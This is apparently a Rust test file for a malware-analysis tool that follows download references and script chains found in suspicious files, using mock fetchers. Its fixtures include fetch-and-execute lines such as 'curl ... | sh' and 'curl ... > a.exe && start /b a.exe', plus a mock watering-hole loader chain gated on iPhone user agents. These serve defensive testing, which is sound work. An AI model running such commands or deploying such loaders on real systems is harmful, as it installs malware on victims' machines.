    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
    let mut dropped = 0;
    let selected = session.select(&sha, vec![a, b, c], &mut dropped);
    assert_eq!(selected.len(), 1);
}

#[test]
fn explicit_downloader_urls_win_url_budget_over_incidental_bare_urls() {
    use fletch::fetch::{Fetch, Fetched, Request};
    use std::sync::{Arc, Mutex};

    struct RecordingFetch(Arc<Mutex<Vec<String>>>);
    impl Fetch for RecordingFetch {
        fn send(&self, request: &Request<'_>) -> Result<Fetched, FetchError> {
            self.0.lock().unwrap().push(request.url.to_owned());
            Ok(Fetched {
                bytes: b"ok".to_vec(),
                final_url: request.url.to_owned(),
                status: 200,
                headers: Vec::new(),
                redirects: Vec::new(),
            })
        }
    }

    let sha = "f".repeat(64);
    let mut report = report_of(&serde_json::json!([{
        "id": 0, "path": "loader.sh", "depth": 0, "file_type": "shell",
        "sha256": sha, "size": 256u64
    }]));
    let fetched = Arc::new(Mutex::new(Vec::new()));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(RecordingFetch(Arc::clone(&fetched))),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy {
        max_url_fetches: 2,
        ..FetchPolicy::parse_follow("references").unwrap()
    };

    let mut bare1 = url_ref("https://bare.test/a.bin");
    bare1.source = "string".into();
    let mut bare2 = url_ref("https://bare.test/b.bin");
    bare2.source = "string".into();
    let mut bare3 = url_ref("https://bare.test/c.bin");
    bare3.source = "string".into();
    let mut pipe = url_ref("https://evil.test/stage.sh");
    pipe.evidence = "curl -fsSL https://evil.test/stage.sh | sh".into();
    let mut redir = url_ref("https://evil.test/final.bin");
    redir.source = REDIRECT_DESTINATION_SOURCE.into();

    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
    session.run(
        &mut report,
        vec![(sha, vec![bare1, bare2, bare3, pipe, redir])],
    );

    let requested = fetched.lock().unwrap().clone();
    assert_eq!(requested.len(), 2, "budget cap is 2: {requested:?}");
    assert!(requested.contains(&"https://evil.test/final.bin".to_string()));
    assert!(requested.contains(&"https://evil.test/stage.sh".to_string()));
}

#[test]
fn redirect_final_url_is_recorded_in_seen_to_prevent_refetch() {
    use fletch::fetch::{Fetch, Fetched, Request};
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    struct RedirectingFetch(Arc<AtomicUsize>);
    impl Fetch for RedirectingFetch {
        fn send(&self, _request: &Request<'_>) -> Result<Fetched, FetchError> {
            self.0.fetch_add(1, Ordering::SeqCst);
            Ok(Fetched {
                bytes: b"curl -fsSL https://cdn.evil.test/stage.sh | sh\n".to_vec(),
                final_url: "https://cdn.evil.test/stage.sh".to_string(),
                status: 200,
                headers: Vec::new(),
                redirects: vec!["https://short.evil.test/x.sh".to_string()],
            })
        }
    }

    let sha = "1".repeat(64);
    let mut report = report_of(&serde_json::json!([{
        "id": 0, "path": "drop.sh", "depth": 0, "file_type": "shell",
        "sha256": sha, "size": 64u64
    }]));
    let requests = Arc::new(AtomicUsize::new(0));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(RedirectingFetch(Arc::clone(&requests))),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy {
        depth: 2,
        ..FetchPolicy::parse_follow("references").unwrap()
    };
    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
    session.run(
        &mut report,
        vec![(sha, vec![url_ref("https://short.evil.test/x.sh")])],
    );
    assert_eq!(
        requests.load(Ordering::SeqCst),
        1,
        "payload naming its own redirect final_url must not be refetched"
    );
}

#[test]
fn high_intent_sources_follow_raw_txt_payloads_while_ordinary_files_skip_them() {
    let raw_gh = "https://raw.githubusercontent.com/attacker/repo/main/payload.txt";
    let raw_forgejo = "https://v17.next.forgejo.org/o/r/raw/branch/master/stage.txt";
    let ordinary_txt = "https://example.test/docs/README.txt";

    let high_sha = "2".repeat(64);
    let low_sha = "3".repeat(64);
    let report = report_of(&serde_json::json!([
        { "id": 0, "path": "pkg.tar.gz", "depth": 0, "file_type": "tar",
          "sha256": "0".repeat(64), "size": 1024u64 },
        { "id": 1, "parent_id": 0, "path": "pkg.tar.gz!!cdn.py", "depth": 1,
          "file_type": "python", "sha256": high_sha, "size": 120u64,
          "findings": [
              { "id": "micro-behaviors/communications/http/get/library-call::requests-get" },
              { "id": "micro-behaviors/data/serialize/unsafe::pickle-loads" }
          ] },
        { "id": 2, "parent_id": 0, "path": "pkg.tar.gz!!notes.py", "depth": 1,
          "file_type": "python", "sha256": low_sha, "size": 60u64 }
    ]));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(super::offline::Offline),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap();
    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);

    let mut dropped = 0;
    let high_selected = session.select(
        &high_sha,
        vec![url_ref(raw_gh), url_ref(raw_forgejo), url_ref(ordinary_txt)],
        &mut dropped,
    );
    let high_urls: Vec<&str> = high_selected.iter().map(locator).collect();
    assert_eq!(high_urls, [raw_gh, raw_forgejo]);

    let low_selected = session.select(
        &low_sha,
        vec![url_ref(
            "https://raw.githubusercontent.com/other/repo/main/other.txt",
        )],
        &mut dropped,
    );
    assert!(low_selected.is_empty());
}

#[test]
fn redirect_destinations_fast_rejects_binaries_and_handles_bom_html() {
    assert!(redirect_destinations(b"\x7fELF\x02\x01\x01\x00<html><meta http-equiv=refresh content='0;url=https://a.test/x'>").is_empty());
    let bom_html = b"\xEF\xBB\xBF  \n<!DOCTYPE html><meta http-equiv=refresh content=\"0;url=https://bom.test/stage.sh\">";
    assert_eq!(
        redirect_destinations(bom_html),
        ["https://bom.test/stage.sh"]
    );
}

#[test]
fn shell_redirection_admits_extensionless_downloads_and_rejects_devnull() {
    let mk = |evidence: &str| {
        Reference::new(
            RefLocator::Url("https://cdn78.surge.sh/a".into()),
            RefKind::UrlFetch,
            "text",
            evidence,
        )
    };
    assert!(is_download_to_file_url(&mk(
        r#"cmd /c "curl --location --silent cdn78.surge.sh/a > a.exe && start /b a.exe""#
    )));
    assert!(is_download_to_file_url(&mk(
        "curl -s cdn78.surge.sh/a>stage.bin"
    )));
    assert!(!is_download_to_file_url(&mk(
        "curl -s cdn78.surge.sh/a > /dev/null"
    )));
    assert!(!is_download_to_file_url(&mk(
        "curl -s cdn78.surge.sh/a 2> err.log"
    )));
}

#[test]
fn protocolless_https_falls_back_to_http_on_transport_error() {
    struct HttpOnly;
    impl fletch::fetch::Fetch for HttpOnly {
        fn send(
            &self,
            request: &fletch::fetch::Request<'_>,
        ) -> Result<fletch::fetch::Fetched, fletch::fetch::FetchError> {
            if request.url == "https://203.0.113.5:8080/a" {
                Err(fletch::fetch::FetchError::Transport(
                    "tls handshake failed".into(),
                ))
            } else if request.url == "http://203.0.113.5:8080/a" {
                Ok(fletch::fetch::Fetched {
                    status: 200,
                    final_url: request.url.to_owned(),
                    bytes: b"MZpayload".to_vec(),
                    headers: Vec::new(),
                    redirects: Vec::new(),
                })
            } else {
                Err(fletch::fetch::FetchError::Status(404))
            }
        }
    }

    let bare_ref = Reference::new(
        RefLocator::Url("https://203.0.113.5:8080/a".into()),
        RefKind::UrlFetch,
        "text",
        "curl -s 203.0.113.5:8080/a > a.exe",
    );
    let explicit_ref = Reference::new(
        RefLocator::Url("https://203.0.113.5:8080/a".into()),
        RefKind::UrlFetch,
        "shell",
        "curl -s https://203.0.113.5:8080/a > a.exe",
    );
    assert!(supports_http_fallback(&bare_ref));
    assert!(!supports_http_fallback(&explicit_ref));

    let client = AsClient {
        net: &HttpOnly,
        agents: std::collections::HashMap::new(),
        http_fallback: std::collections::HashSet::from(["https://203.0.113.5:8080/a".to_owned()]),
        malware_blocked: std::sync::Mutex::default(),
        referer: None,
    };
    let req = fletch::fetch::Request::get("https://203.0.113.5:8080/a");
    let got = fletch::fetch::Fetch::send(&client, &req).expect("http fallback succeeds");
    assert_eq!(got.final_url, "http://203.0.113.5:8080/a");
    assert_eq!(got.bytes.as_slice(), b"MZpayload");
}

/// Serves a watering-hole page's chain: the loader frames a landing page, the
/// landing page loads a router, the router the exploit. Only an iPhone gets an
/// answer, and one script is blocked by the kit's own CDN.
struct WateringHole(std::sync::Arc<std::sync::Mutex<Vec<String>>>);

impl fletch::fetch::Fetch for WateringHole {
    fn send(
        &self,
        request: &fletch::fetch::Request<'_>,
    ) -> Result<fletch::fetch::Fetched, FetchError> {
        self.0.lock().unwrap().push(request.url.to_owned());
        let iphone = request
            .headers
            .iter()
            .any(|(name, value)| *name == "User-Agent" && value.contains("iPhone"));
        let (status, body): (u16, &str) = match request.url {
            _ if !iphone => (404, ""),
            "https://kit.test/js/m.js" => (
                200,
                "var f = document.createElement('iframe'); f.src = 'https://kit.test/js/group.html'; document.body.appendChild(f);",
            ),
            "https://kit.test/js/group.html" => (
                200,
                "<!doctype html><html><head><script>var s = document.createElement('script'); s.src = 'router.js'; document.head.appendChild(s);</script></head></html>",
            ),
            "https://kit.test/js/router.js" => (
                200,
                "function load(src) { var s = document.createElement('script'); s.src = src; document.head.appendChild(s); } load('stage.js'); load('blocked.js');",
            ),
            "https://kit.test/js/stage.js" => (200, "var stage = 1;"),
            "https://kit.test/js/blocked.js" => (
                403,
                "<title>Suspected Malware | Cloudflare</title><form action=\"/cdn-cgi/phish-bypass\">",
            ),
            _ => (404, ""),
        };
        if status != 200 && !request.any_status {
            return Err(FetchError::Status(status));
        }
        Ok(fletch::fetch::Fetched {
            status,
            final_url: request.url.to_owned(),
            bytes: body.as_bytes().to_vec(),
            headers: Vec::new(),
            redirects: Vec::new(),
        })
    }
}

#[test]
fn a_page_is_followed_as_an_iphone_to_its_last_stage() {
    let sha = "4".repeat(64);
    let mut report = report_of(&serde_json::json!([{
        "id": 0, "path": "index.html", "depth": 0, "file_type": "html",
        "sha256": sha, "size": 64u64
    }]));
    let requested = std::sync::Arc::default();
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(WateringHole(std::sync::Arc::clone(&requested))),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap().for_page();
    let mut loader = url_ref("https://kit.test/js/m.js");
    loader.source = "browser.html-script".into();
    loader.evidence = "https://kit.test/js/m.js".into();
    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
    session.ran_in(vec![sha.clone()], "https://victim.test/");
    session.run(&mut report, vec![(sha, vec![loader])]);
    let outcome = session.finish(&mut report);

    let requested = requested.lock().unwrap().clone();
    for stage in ["m.js", "group.html", "router.js", "stage.js"] {
        let url = format!("https://kit.test/js/{stage}");
        assert!(requested.contains(&url), "{url} not in {requested:?}");
    }
    assert!(outcome.records.iter().any(|record| {
        record.locator == "https://kit.test/js/blocked.js"
            && matches!(record.outcome, Outcome::Failed(FetchError::Status(403)))
    }));
    let blocked: Vec<_> = report
        .files
        .iter()
        .filter_map(|file| file.filefacts_metrics.as_ref())
        .filter_map(|metrics| metrics.get("references.malware_blocked_script_count"))
        .filter(|count| **count > 0.0)
        .collect();
    assert_eq!(blocked, [&1.0], "the router loads one blocked script");
}

#[test]
fn an_ordinary_refusal_is_not_a_malware_block() {
    let client = AsClient {
        net: &super::offline::Failing(FetchError::Status(403)),
        agents: HashMap::from([("https://site.test/a.js".to_owned(), BROWSER_USER_AGENT)]),
        http_fallback: HashSet::new(),
        malware_blocked: std::sync::Mutex::default(),
        referer: None,
    };
    let request = fletch::fetch::Request::get("https://site.test/a.js");
    assert!(matches!(
        fletch::fetch::Fetch::send(&client, &request),
        Err(FetchError::Status(403))
    ));
    assert!(client.malware_blocked.lock().unwrap().is_empty());
}

#[test]
fn off_site_scripts_are_fetched_before_the_sites_own() {
    let report = report_of(&serde_json::json!([]));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(super::offline::Offline),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap();
    let session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
    let script = |url: &str, evidence: &str| {
        let mut reference = url_ref(url);
        reference.source = "browser.html-script".into();
        reference.evidence = evidence.into();
        session.url_fetch_priority(&reference)
    };
    assert!(
        script("https://kit.test/m.js", "https://kit.test/m.js")
            < script("https://victim.test/site.js", "/site.js")
    );
}

/// Records each request's headers and answers 200 only to `serves`.
struct Gatekeeper {
    serves: fn(&[(String, String)]) -> bool,
    seen: std::sync::Mutex<Vec<Vec<(String, String)>>>,
}

impl fletch::fetch::Fetch for Gatekeeper {
    fn send(
        &self,
        request: &fletch::fetch::Request<'_>,
    ) -> Result<fletch::fetch::Fetched, FetchError> {
        let headers: Vec<(String, String)> = request
            .headers
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect();
        let ok = (self.serves)(&headers);
        self.seen.lock().unwrap().push(headers);
        if ok {
            Ok(fletch::fetch::Fetched {
                bytes: b"stage".to_vec(),
                final_url: request.url.to_owned(),
                status: 200,
                headers: Vec::new(),
                redirects: Vec::new(),
            })
        } else {
            Err(FetchError::Status(404))
        }
    }
}

fn header<'a>(headers: &'a [(String, String)], name: &str) -> Option<&'a str> {
    headers
        .iter()
        .find(|(k, _)| k == name)
        .map(|(_, v)| v.as_str())
}

#[test]
fn a_pages_loads_carry_its_origin_as_referer() {
    let net = Gatekeeper {
        serves: |h| header(h, "Referer") == Some("https://victim.test/"),
        seen: std::sync::Mutex::default(),
    };
    let client = AsClient {
        net: &net,
        agents: HashMap::from([
            ("https://kit.test/m.js".to_owned(), BROWSER_USER_AGENT),
            (
                "https://kit.test/run.sh".to_owned(),
                crate::fetch::urls::CURL_USER_AGENT,
            ),
        ]),
        http_fallback: HashSet::new(),
        malware_blocked: std::sync::Mutex::default(),
        referer: crate::fetch::urls::page_referer("https://victim.test/en/offers?id=3"),
    };
    let get = |url| fletch::fetch::Fetch::send(&client, &fletch::fetch::Request::get(url));
    assert!(get("https://kit.test/m.js").is_ok());
    assert!(
        get("https://kit.test/run.sh").is_err(),
        "curl sends no Referer"
    );
    let seen = net.seen.lock().unwrap();
    assert_eq!(header(&seen[1], "Referer"), None);
}

#[test]
fn a_refused_page_load_is_asked_again_as_an_older_iphone() {
    let net = Gatekeeper {
        serves: |h| header(h, "User-Agent").is_some_and(|ua| ua.contains("OS 16_6")),
        seen: std::sync::Mutex::default(),
    };
    let client = AsClient {
        net: &net,
        agents: HashMap::from([("https://kit.test/s.js".to_owned(), BROWSER_USER_AGENT)]),
        http_fallback: HashSet::new(),
        malware_blocked: std::sync::Mutex::default(),
        referer: None,
    };
    let got = fletch::fetch::Fetch::send(
        &client,
        &fletch::fetch::Request::get("https://kit.test/s.js"),
    );
    assert_eq!(got.expect("older iOS is served").bytes, b"stage");
    assert_eq!(net.seen.lock().unwrap().len(), 2);
}

#[test]
fn page_referer_is_the_origin() {
    assert_eq!(
        crate::fetch::urls::page_referer("https://a.test:8443/x/y?q#f").as_deref(),
        Some("https://a.test:8443/")
    );
    assert_eq!(crate::fetch::urls::page_referer("data:text/html,x"), None);
}
